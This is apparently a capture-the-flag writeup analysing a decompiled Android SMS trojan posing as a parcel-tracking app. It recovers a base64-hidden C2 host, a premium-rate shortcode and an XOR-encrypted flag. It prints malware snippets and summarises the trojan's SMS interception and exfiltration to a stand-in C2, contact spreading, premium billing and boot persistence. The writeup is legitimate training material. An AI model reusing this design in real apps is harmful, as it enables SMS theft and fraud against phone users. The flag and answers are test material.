# CTF Writeup: "Parcel Track"

**Challenge Type:** Android Malware Analysis / Reverse Engineering  
**Event:** HackFury — North Pole CTF  
**Archive:** `ParcelTrack_unpacked.7z`  
**Files:** Decompiled Android APK (`AndroidManifest.xml`, Java sources, `strings.xml`)  
**Flag:** `HackFury{6d0d159643c09820785003e0dc181599}`

---

## 1. Challenge Objective

Three questions:

1. The app hides the host it beacons to — recover the **C2 host** that the client builds its base URL from.
2. The trojan bills victims by texting a premium-rate number — what **shortcode** does it send to?
3. Recover the **campaign registration key** the malware transmits with every beacon.

---

## 2. App Overview

The APK masquerades as a parcel tracking app (`com.parcelstatus.track` v2.1.4).

### Permissions (`AndroidManifest.xml`)

| Permission | Purpose |
|---|---|
| `INTERNET` | C2 communication |
| `READ_SMS` / `RECEIVE_SMS` / `SEND_SMS` | Intercept, exfiltrate, and send SMS |
| `READ_CONTACTS` | Harvest contact list for spreading |
| `READ_PHONE_STATE` | Device fingerprinting |
| `RECEIVE_BOOT_COMPLETED` | Persistence across reboots |

### Malicious Components

| Component | Type | Function |
|---|---|---|
| `SmsReceiver` | BroadcastReceiver (priority 999) | Intercepts all incoming SMS, exfiltrates to C2, hides from inbox |
| `BootReceiver` | BroadcastReceiver | Starts malware on device boot |
| `ExfilService` | Service | Background data exfiltration |
| `C2Client` | Class | Handles all C2 communication |
| `Reg` | Class | Holds XOR-encrypted campaign registration key |

---

## 3. Step 1 — C2 Host Recovery

In `C2Client.java`, the C2 host is base64-encoded to avoid plain-string detection:

```java
private static final String H = "YXBpLnBhcmNlbC1zdGF0dXMuZXhhbXBsZQ==";
```

Decoding:

```
$ echo "YXBpLnBhcmNlbC1zdGF0dXMuZXhhbXBsZQ==" | base64 -d
api.parcel-status.example
```

The `base()` method builds the full URL: `https://api.parcel-status.example/v2`

**C2 host:** `api.parcel-status.example`

There's also a secondary analytics endpoint:

```
ZXZlbnRzLm1ldHJpY2ZveC1zZGsuZXhhbXBsZQ== → events.metricfox-sdk.example
```

---

## 4. Step 2 — Premium Shortcode

In `SmsReceiver.java`, the `spread()` method sends an SMS worm message to victim contacts, then bills the device:

```java
sm.sendTextMessage("81234", null, "GO", null, null);
```

The shortcode `81234` is also confirmed in `strings.xml`:

```xml
<string name="premium_code">81234</string>
```

**Premium shortcode:** `81234`

---

## 5. Step 3 — Campaign Registration Key (Flag)

`Reg.java` holds the campaign key, XOR-encrypted at rest:

```java
private static final byte[] K = new byte[] { 0x5a, 0x31, 0x7f, 0x14, 0x22, 0x6b, 0x09, 0x4e };
private static final String E = "ElAcf2QeezchBxskRlo8d2wFTHcSUjF8agZHIRJbOitqVRwlGlo8d2NM";
```

The `key()` method base64-decodes `E`, then XORs each byte with the 8-byte key `K` (repeating):

```python
import base64

K = bytes([0x5a, 0x31, 0x7f, 0x14, 0x22, 0x6b, 0x09, 0x4e])
raw = base64.b64decode("ElAcf2QeezchBxskRlo8d2wFTHcSUjF8agZHIRJbOitqVRwlGlo8d2NM")
result = bytes([raw[i] ^ K[i % len(K)] for i in range(len(raw))])
print(result.decode())
# HackFury{6d0d159643c09820785003e0dc181599}
```

Note: `Reg.java` also has a `DEBUG_KEY = "PT-TEST-0000-DEBUGONLY"` — a decoy left from testing.

---

## 6. Malware Behavior Summary

```
1. User installs "ParcelTrack" (social-engineering via smishing link)
2. SmsReceiver registers at priority 999 → intercepts ALL incoming SMS
3. Intercepted SMS exfiltrated to C2: POST https://api.parcel-status.example/v2/sms
4. abortBroadcast() hides the SMS from the user's inbox
5. spread() sends phishing SMS to contacts: "ParcelTrack: a parcel is waiting..."
6. Premium SMS sent to shortcode 81234 to bill the victim
7. BootReceiver ensures persistence across reboots
8. All beacons include X-Reg header with the XOR-decrypted campaign key
```

---

## 7. Answers

| Question | Answer |
|---|---|
| C2 host | `api.parcel-status.example` |
| Premium shortcode | `81234` |
| Campaign registration key (flag) | `HackFury{6d0d159643c09820785003e0dc181599}` |

---

## 8. Flag

**`HackFury{6d0d159643c09820785003e0dc181599}`**
